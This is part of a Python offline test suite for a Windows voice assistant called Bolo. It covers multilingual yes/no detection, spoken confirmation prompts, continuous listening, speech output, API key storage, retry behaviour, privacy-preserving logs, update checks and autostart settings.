        api.speak("Done.", "ta-IN")
    assert used == [api.SPEAKERS["Shubh, lively"], api.SPEAKERS["Shubh, calm"], api.SPEAKERS["Shubh, lively"]], "a wrong setting changes nothing"
    os.environ.pop("BOLO_SPEAKER")
    if before is not None:
        os.environ["BOLO_SPEAKER"] = before


def test_asking_aloud():
    for text in ("Yes.", "ஆமா", "சரி, பண்ணு", "हाँ, ठीक है", "అవును", "হ্যাঁ", "Okay, save it"):
        assert bolo.means_yes(text) is True, text
    for text in ("No.", "don't do it", "வேண்டாம்", "नहीं", "yes, no", "ok cancel"):
        assert bolo.means_yes(text) is False, text
    for text in ("", "है", "do it", "yes open the other file", "what is this"):
        assert bolo.means_yes(text) is None, text

    said, pressed, over = [], [], threading.Event()
    setting = os.environ.pop("BOLO_VOICE", None)
    api.speak = lambda words, language: said.append(words) or over.set() or b""
    bolo.hush = lambda: None
    for question in ("Change secret.xlsx?\n\nFan, 2899", "Send the text in secret.txt to Sarvam, to rewrite it?", 'Bolo wants to click "Send".\n\nIn: secret'):
        over.clear()
        bolo.ask_aloud(question, over)
        assert over.wait(2)
    assert said == ["Shall I save this change?", "Shall I send this to Sarvam?", 'Bolo wants to click "Send". Is that okay?']
    os.environ["BOLO_VOICE"] = "off"
    bolo.ask_aloud("Change it?", over)
    assert len(said) == 3
    os.environ.pop("BOLO_VOICE")
    if setting is not None:
        os.environ["BOLO_VOICE"] = setting

    for question, spoken in (('Bolo wants to click "Send".\n\nIn: Inbox - Gmail\n\nAllow it?', True), ('Bolo wants to click "Delete".\n\nIn: Files', True),
                             ("Change order.xlsx?\n\n₹20", True), ("Send “bill.png” to Sarvam to read it?\n\n₹0.50 of your Sarvam credit.", True),
                             ('Bolo wants to click "Pay ₹500".\n\nIn: Shop', False), ('Bolo wants to click "Confirm".\n\nIn: x', False),
                             ('Bolo wants to click "Send".\n\nIn: Bank transfer', False), ('Bolo wants to click "Install".\n\nIn: x', False),
                             ('Bolo wants to click a button that has no name. It looks like "x".\n\nIn: x', False)):
        assert bolo.takes_a_spoken_yes(question) is spoken, question

    held, answers = [True], []
    win.is_held, win.user32, bolo.show, win.play = lambda vk: held[0], Reply(GetForegroundWindow=lambda: 1), lambda *_: None, lambda *_: None
    recorder.record, api.hear = lambda *_: recording(), lambda *_: (answers.pop(0) if answers else "hm", "ta-IN")
    win.answer = lambda yes: pressed.append(yes) or over.set()
    os.environ["BOLO_VOICE"] = "off"
    for question, answers, expected in (("Change it?", ["something else", "ஆமா"], [True]), ('Bolo wants to click "Send".', ["yes"], [True]),
                                        ('Bolo wants to click "Pay".', ["yes", "yes", "no"], [False])):
        over, pressed = threading.Event(), []
        hint = bolo.ask_aloud(question, over)
        assert over.wait(3) and pressed == expected and ("click" in hint) == ("Pay" in question), question
    os.environ.pop("BOLO_VOICE")
    if setting is not None:
        os.environ["BOLO_VOICE"] = setting


def test_listening_all_the_time():
    def record(loud, end=1000, deaf=lambda now: False):
        """The pieces that were sent, as (start, end), and why it ended."""
        sent = []
        shown, pieces, running = pretend_microphone(lambda now: set(), loud)
        sleep = recorder.time.sleep
        recorder.time.sleep = lambda seconds: sleep(seconds) or (recorder.live.clear() if recorder.time.monotonic() > end else None)
        recorder.live.set()
        why = recorder.listen_on(lambda wav: sent.append(pieces[-1]), lambda: deaf(recorder.time.monotonic()))
        assert not running and not recorder.live.is_set(), "the microphone is free again"
        return sent, why

    talking = lambda *times: lambda now: 0.6 if any(a < now < b for a, b in times) else 0.01  # noqa: E731
    sent, _ = record(talking((1, 3), (5, 7), (7.3, 9)), end=12)
    assert len(sent) == 2 and 3.7 < sent[0][1] < 4 and 9.7 < sent[1][1] < 10, "each request goes off at its own pause, and it listens on"
    assert sent[0][0] <= 1 and sent[1][0] <= 5, "with its first word"
    assert not record(talking((3, 3.05)), end=10)[0], "a click is no speech"
    sent, why = record(talking((1, 2)))
    assert len(sent) == 1 and "nothing for a while" in why, "a forgotten microphone goes off"
    sent, _ = record(talking((1, 3), (5, 9), (12, 13)), end=16, deaf=lambda now: 4.5 < now < 9.5)
    assert len(sent) == 2 and sent[1][0] >= 9.4, "it doesn't hear itself"
    sent, _ = record(talking((1, 8)), end=12, deaf=lambda now: 3 < now < 10)
    assert len(sent) == 1 and sent[0][1] <= 3.1, "what came before is kept"
    assert max(end - start for start, end in record(lambda now: 0.6, end=70)[0]) < 28.2

    recorder.start = lambda name: (_ for _ in ()).throw(OSError("gone"))
    recorder.live.set()
    assert recorder.listen_on(None, None) == "gone" and not recorder.live.is_set()


def test_requests_while_listening_all_the_time():
    done, spoken, shown, pressed = [], [], [], []
    says = {}

    def say(*texts):
        for text in texts:
            wav = recording(seconds=1 + len(says) / 10)
            says[wav] = text
            bolo.heard(wav)

    api.hear, bolo.show, bolo.talk = lambda wav, terms: (says[wav], "ta-IN"), lambda *message: shown.append(message), lambda *words: spoken.append(words)
    win.user32, win.process_id, win.is_held, bolo.hush = Reply(GetForegroundWindow=lambda: 10 + len(done)), lambda window: 0, lambda vk: False, lambda: None
    bolo.act = lambda request, window: done.append((request, window)) or (("say", "Five.") if "?" in request else ("done", "ok"))
    win.stop.clear(), recorder.live.set(), bolo.recorded.clear()
    bolo.asking = None
    say("open youtube", "", "search aeroplane", "how many?")
    for _ in range(4):
        bolo.turn()
    assert done == [("open youtube", 10), ("search aeroplane", 11), ("how many?", 12)], "in order, each in the window in front by then"
    assert spoken == [("Five.", "ta-IN")], "it speaks only when there is something to tell"

    bolo.asking, win.answer = threading.Event(), pressed.append
    api.later = lambda call, *values: call(*values) if call == bolo.spoken_answer else Reply(result=lambda: call(*values), done=lambda: True)
    say("yes")
    assert not pressed and not bolo.recorded, "paying needs a click, and it is no request either"
    bolo.asked = time.monotonic()
    say("write a mail")
    assert not pressed and bolo.recorded.pop(), "that was said before the question"
    bolo.asked = 0.0
    bolo.by_voice = True
    say("open youtube", "ஆமா")
    assert pressed == [True] and not bolo.recorded
    bolo.asking = None
    say("Stop listening.")
    bolo.turn()
    assert not recorder.live.is_set() and len(done) == 3


def test_talk():
    played, setting = [], os.environ.pop("BOLO_VOICE", None)
    bolo.hush, bolo.mci, bolo.sarvam = lambda: played.append("hush"), played.append, lambda *asked: asks.append(asked[1:]) or b"sound"
    asks = []
    with tempfile.TemporaryDirectory() as folder:
        bolo.VOICE = Path(folder) / "voice.wav"
        bolo.talk("Done.", "en-IN")
        assert played[-1] == "play voice" and bolo.VOICE.read_bytes() == b"sound", "it speaks unless that is switched off"
        bolo.talk("Done.", "ta-IN"), bolo.talk("முடிஞ்சது.", "ta-IN")
        assert asks[1:] == [("Done.", "en-IN"), ("முடிஞ்சது.", "ta-IN")], "English words get English sounds"
        for problem in (OSError("no sound"), screen.Stopped("Stopped.")):
            def fail(*_, problem=problem):
                raise problem
            played.clear()
            bolo.sarvam = fail
            bolo.talk("Done.", "en-IN")
            assert not played, "the work is done, so a silent voice is no problem"
        os.environ["BOLO_VOICE"] = "off"
        bolo.sarvam = lambda *_: 1 / 0
        bolo.talk("Done.", "en-IN")
        bolo.listen, played[:] = lambda: False, []
        win.stop.set()
        bolo.turn()
        assert played == ["hush"], "Esc also ends what is being said"
        bolo.turn()
        assert played == ["hush"]
    os.environ.pop("BOLO_VOICE")
    if setting is not None:
        os.environ["BOLO_VOICE"] = setting


def test_read_paper():
    def block(text, order):
        return Reply(text=text, reading_order=order)

    states, before = ["pending", "running", "completed"], api.spent
    api.time = Reply(monotonic=lambda: 0, sleep=lambda _: None)
    api.client = Reply(doc_ai=Reply(
        parse=lambda file, output_format: Reply(job_id="j"),
        get_status=lambda job_id: Reply(status=states.pop(0), usage=Reply(pages_processed=2, pages_failed=None)),
        get_results=lambda job_id: Reply(documents=[Reply(pages=[Reply(blocks=[block("b", 2), block("a", 1), block(None, None)]), Reply(blocks=[block("c", 1)]), Reply(blocks=None)])])))
    assert api.read_paper(b"", ".pdf", "application/pdf") == ("a\nb\nc", 0) and round(api.spent - before, 2) == 1
    states[:] = ["failed"]
    try:
        api.read_paper(b"", ".pdf", "application/pdf")
        raise AssertionError("it failed")
    except OSError:
        pass


def test_settings():
    with tempfile.TemporaryDirectory() as folder:
        api.home = lambda: Path(folder)
        env, before = Path(folder) / ".env", os.environ.get("BOLO_VOICE")
        env.write_text("# a note\nSARVAM_API_KEY=example\nBOLO_VOICE=off\n# BOLO_VOICE=x\n", encoding="utf-8-sig")
        api.save_setting("BOLO_VOICE", "on")
        assert env.read_text(encoding="utf-8") == "# a note\nSARVAM_API_KEY=example\n# BOLO_VOICE=x\nBOLO_VOICE=on\n"
        assert os.environ.pop("BOLO_VOICE") == "on" and os.listdir(folder) == [".env"]
        if before is not None:
            os.environ["BOLO_VOICE"] = before


def test_home():
    assert api.home() == Path(api.__file__).parent, "next to the code"
    before = os.environ["APPDATA"]
    with tempfile.TemporaryDirectory() as folder:
        os.environ["APPDATA"], sys.frozen = folder, True  # as in Bolo.exe
        try:
            assert api.home() == Path(folder) / "Bolo" and api.home().is_dir()
        finally:
            os.environ["APPDATA"] = before
            del sys.frozen


def test_first_key():
    before = os.environ.pop("SARVAM_API_KEY", None)
    api.SarvamAI = lambda api_subscription_key, timeout: api_subscription_key
    with tempfile.TemporaryDirectory() as folder:
        api.home = lambda: Path(folder)
        assert not api.load_key()
        try:
            api.connect()
            raise AssertionError("there is no key")
        except SystemExit:
            pass
        for wrong in ("", "   ", "short", "two words that are long enough", "எழுத்துக்கள்எழுத்துக்கள்", "line\nbreak_long_enough"):
            assert not api.save_key(wrong) and not os.listdir(folder), "nothing is saved"
        assert api.save_key('  "example_key_1234567890"\n') and api.load_key() == "example_key_1234567890"
        assert (Path(folder) / ".env").read_text(encoding="utf-8") == "SARVAM_API_KEY=example_key_1234567890\n"
        assert api.client == "example_key_1234567890", "ready to work at once"
        assert api.save_key("another_key_1234567890") and api.load_key() == "another_key_1234567890", "it can be changed"
        os.environ["SARVAM_API_KEY"] = "an_old_key_set_in_windows"
        assert api.load_key() == "another_key_1234567890", "the key saved in Bolo stays after a restart"
        os.environ["SARVAM_API_KEY"] = "an_old_key_set_in_windows"
        (Path(folder) / ".env").write_text("SARVAM_API_KEY=\n", encoding="utf-8")
        assert api.load_key() == "an_old_key_set_in_windows", "an empty line in .env changes nothing"
        (Path(folder) / ".env").write_text("SARVAM_API_KEY=x\n", encoding="utf-16")
        del os.environ["SARVAM_API_KEY"]
        assert api.load_key() == "x", "Notepad and PowerShell can save it as UTF-16"
        (Path(folder) / ".env").write_bytes(b"# note\n" + "SARVAM_API_KEY=y\n".encode("utf-16-le"))
        assert api.load_key() == "y", "PowerShell's >> adds UTF-16 to a file that isn't"
        assert api.save_key("example_key_1234567890") and api.load_key() == "example_key_1234567890"
        del os.environ["SARVAM_API_KEY"]
        api.home = lambda: Path(folder) / "missing"
        try:
            api.save_key("example_key_1234567890")
            raise AssertionError("it can't be saved there")
        except OSError:
            assert "SARVAM_API_KEY" not in os.environ, "Bolo must not start behind the error"
        os.environ["SARVAM_API_KEY"] = "x"
    del os.environ["SARVAM_API_KEY"]
    if before is not None:
        os.environ["SARVAM_API_KEY"] = before


def test_when_sarvam_is_busy():
    busy, waited = api.TooManyRequestsError.__new__(api.TooManyRequestsError), []
    api.pause = lambda seconds: waited.append(seconds)
    api.client = Sarvam(replies=["ok"])
    answer, left = api.client.chat.completions_v2, [2]

    def sometimes(**options):
        if left[0]:
            left[0] -= 1
            raise busy
        return answer(**options)

    api.client.chat.completions_v2 = sometimes
    assert api.chat(api.EYES, "", "") == "ok" and waited == [2, 4], "a long task survives a busy moment"
    left[0] = 99
    try:
        api.chat(api.EYES, "", "")
        raise AssertionError("it never gives up")
    except api.TooManyRequestsError:
        assert left[0] == 95


def test_without_internet():
    shown, waited, left, sent = [], [], [3], []
    overlay.update = lambda text, state: shown.append(text)

    def transcribe(**options):
        sent.append(options["file"][1])
        if left[0]:
            left[0] -= 1
            raise problem
        return Reply(text="I said this.", transcript="I said this.", language_code="en-IN")

    api.client = Reply(dictate=Reply(transcribe=transcribe), speech_to_text=Reply(transcribe=transcribe))
    api.pause = lambda seconds: waited.append(seconds)
    problem, sound = httpx.ConnectError("no route"), recording()
    assert api.dictate(sound, []) == "I said this." and sent == [sound] * 4, "what was said isn't lost"
    assert "kept" in shown[-1] and len(waited) == 3
    left[0] = 1
    assert api.hear(sound, [])[0] == "I said this."
    left[0] = 999
    waited.clear()
    try:
        api.dictate(sound, [])
        raise AssertionError("it never gives up")
    except httpx.ConnectError:
        assert 45 < sum(waited) < 90, "about a minute"
    waited.clear()
    problem = httpx.ReadTimeout("slow")
    try:
        api.dictate(sound, [])
        raise AssertionError("it waited long enough already")
    except httpx.ReadTimeout:
        assert not waited
    api.pause, problem, left[0], before = lambda seconds: True, httpx.ConnectError("x"), 999, len(sent)
    try:
        api.dictate(sound, [])
        raise AssertionError("Esc ends it")
    except httpx.ConnectError:
        assert len(sent) == before + 1

    def esc_meanwhile(**options):
        sent.append(1), win.stop.set(), bolo.turn()  # it is over before this attempt fails
        raise httpx.ConnectError("x")

    api.client.dictate.transcribe, api.pause, bolo.listen = esc_meanwhile, lambda seconds: False, lambda: False
    before = len(sent)
    shown.clear()
    try:
        api.dictate(sound, [])
        raise AssertionError("Esc ends it")
    except httpx.ConnectError:
        assert len(sent) == before + 1 and not shown, "also while it tries to connect"


def test_log():
    with tempfile.TemporaryDirectory() as folder:
        api.home = lambda: Path(folder)
        about.open_log()
        try:
            bolo.show, bolo.talk, bolo.earlier = lambda *_: None, lambda *_: None, bolo.deque(maxlen=3)
            win.front, win.program, win.process_id, win.window_title = lambda: 1, lambda window: "chrome", lambda window: 0, lambda window: "Secret title"
            win.user32, apps.start, apps.people = Reply(GetForegroundWindow=lambda: 1), lambda *_: None, dict
            apps.installed, win.window_class, win.is_held = lambda: INSTALLED, lambda window: "x", lambda vk: False
            api.client = Sarvam(replies=["open word", 'say "Private answer"'])
            bolo.handle(bolo.VK_DO, 1, "open my private diary in word please now")
            bolo.handle(bolo.VK_DO, 1, "private question about something")
            bolo.write = lambda text, window: ("done", text)
            api.dictate = lambda *_, **__: "private dictation"
            bolo.handle(bolo.VK_TYPE, 1, recording())
            bolo.listen = lambda: False
            bolo.recorded.append((bolo.VK_DO, 1, "private request that fails"))
            api.client = Sarvam()
            bolo.turn()  # there is no answer left, so this breaks
            text = about.log_file().read_text(encoding="utf-8")
            assert "open" in text and "F9" in text and "Right Ctrl" in text and "IndexError" in text and "test_offline.py" in text, text
            assert not [word for word in ("private", "Private", "diary", "Secret", "word") if word in text], text
        finally:
            about.close_log()


def test_new_version():
    answers = {"v1.2": True, "v1.0": False, "v0.9": False, "1.10.1": True, "nonsense": False}
    about.VERSION = "1.0"
    for tag, newer in answers.items():
        about.httpx = Reply(get=lambda *_, **__: Reply(status_code=200, json=lambda tag=tag: {"tag_name": tag}), HTTPError=httpx.HTTPError)
        about.newer = ""
        about.look_for_newer()
        assert bool(about.newer) == newer, tag
    for status, page in ((404, "{}"), (200, "<html>")):
        about.httpx, about.newer = Reply(get=lambda *_, **__: httpx.Response(status, text=page), HTTPError=httpx.HTTPError), ""
        about.look_for_newer()
        assert not about.newer, "no release yet, or a login page of a hotel"

    def offline(*_, **__):
        raise httpx.ConnectError("x")

    about.httpx = Reply(get=offline, HTTPError=httpx.HTTPError)
    about.look_for_newer()
    assert not about.newer, "no internet is no reason to complain"


def test_start_with_windows():
    win.AT_START = r"Software\BoloTest"
    try:
        assert not win.starts_with_windows()
        win.start_with_windows(True)
        assert win.starts_with_windows()
        with win.winreg.OpenKey(win.winreg.HKEY_CURRENT_USER, win.AT_START) as key:
            command = win.winreg.QueryValueEx(key, "Bolo")[0]
        assert command.startswith('"') and command.endswith("--quiet") and "bolo" in command.lower()
        win.start_with_windows(False), win.start_with_windows(False)
        assert not win.starts_with_windows()
    finally:
        win.winreg.DeleteKey(win.winreg.HKEY_CURRENT_USER, win.AT_START)


def test_starting_twice():
    names = win.RUNNING, win.OPEN, win.QUIT
    win.RUNNING, win.OPEN, win.QUIT = (f"{name}Test" for name in names)
    assert win.only_copy() and not win.asked_to(win.OPEN)
    first = win.only_copy.handle
    assert not win.only_copy() and win.asked_to(win.OPEN), "the first one is asked to show itself"
    assert not win.asked_to(win.OPEN), "once"
    win.kernel32.CloseHandle(win.only_copy.handle)
    began = time.monotonic()
    assert not win.quit_other(0.3) and time.monotonic() - began < 2 and win.asked_to(win.QUIT), "it doesn't wait forever"
    win.kernel32.CloseHandle(first)
    assert win.quit_other(0.3), "nothing runs any more"


def test_errors_in_plain_words():
    def failed(status):
        error = Exception()
        error.status_code = status
        return api.explain(error)

    assert "key" in failed(401) and "credit" in failed(402) and "Wait" in failed(429) and "500" in failed(500)
    assert "internet" in api.explain(httpx.ConnectError("x")) and "too long" in api.explain(httpx.ReadTimeout("x"))
    assert api.explain(OSError("Sound: no device")) == "Sound: no device"


if __name__ == "__main__":
    sys.stdout.reconfigure(encoding="utf-8")

    def locked(*_, **__):
        raise AssertionError("an offline test must never touch the real mouse, keyboard, programs or web")

    win.send = win.move_mouse = win.confirm = os.startfile = apps.webbrowser.open = locked
    bolo.VOICE, bolo.ASKED = (Path(tempfile.gettempdir()) / f"bolo-test-{name}.wav" for name in ("voice", "question"))  # a running Bolo has its own
    ui._text_pattern = ui.focused = lambda: None  # and must not read the field that the user is in
    modules = (about, api, apps, bolo, files, instant, keys, os, overlay, paper, recorder, screen, ui, win)
    real = {(module, name): getattr(module, name) for module in modules for name in dir(module) if name != "__file__"}
    for name, test in list(globals().items()):
        if name.startswith("test_"):
            test()
            for (module, attribute), value in real.items():  # undo what the test replaced
                setattr(module, attribute, value)
            print(f"ok  {name}")
    print("PASS")
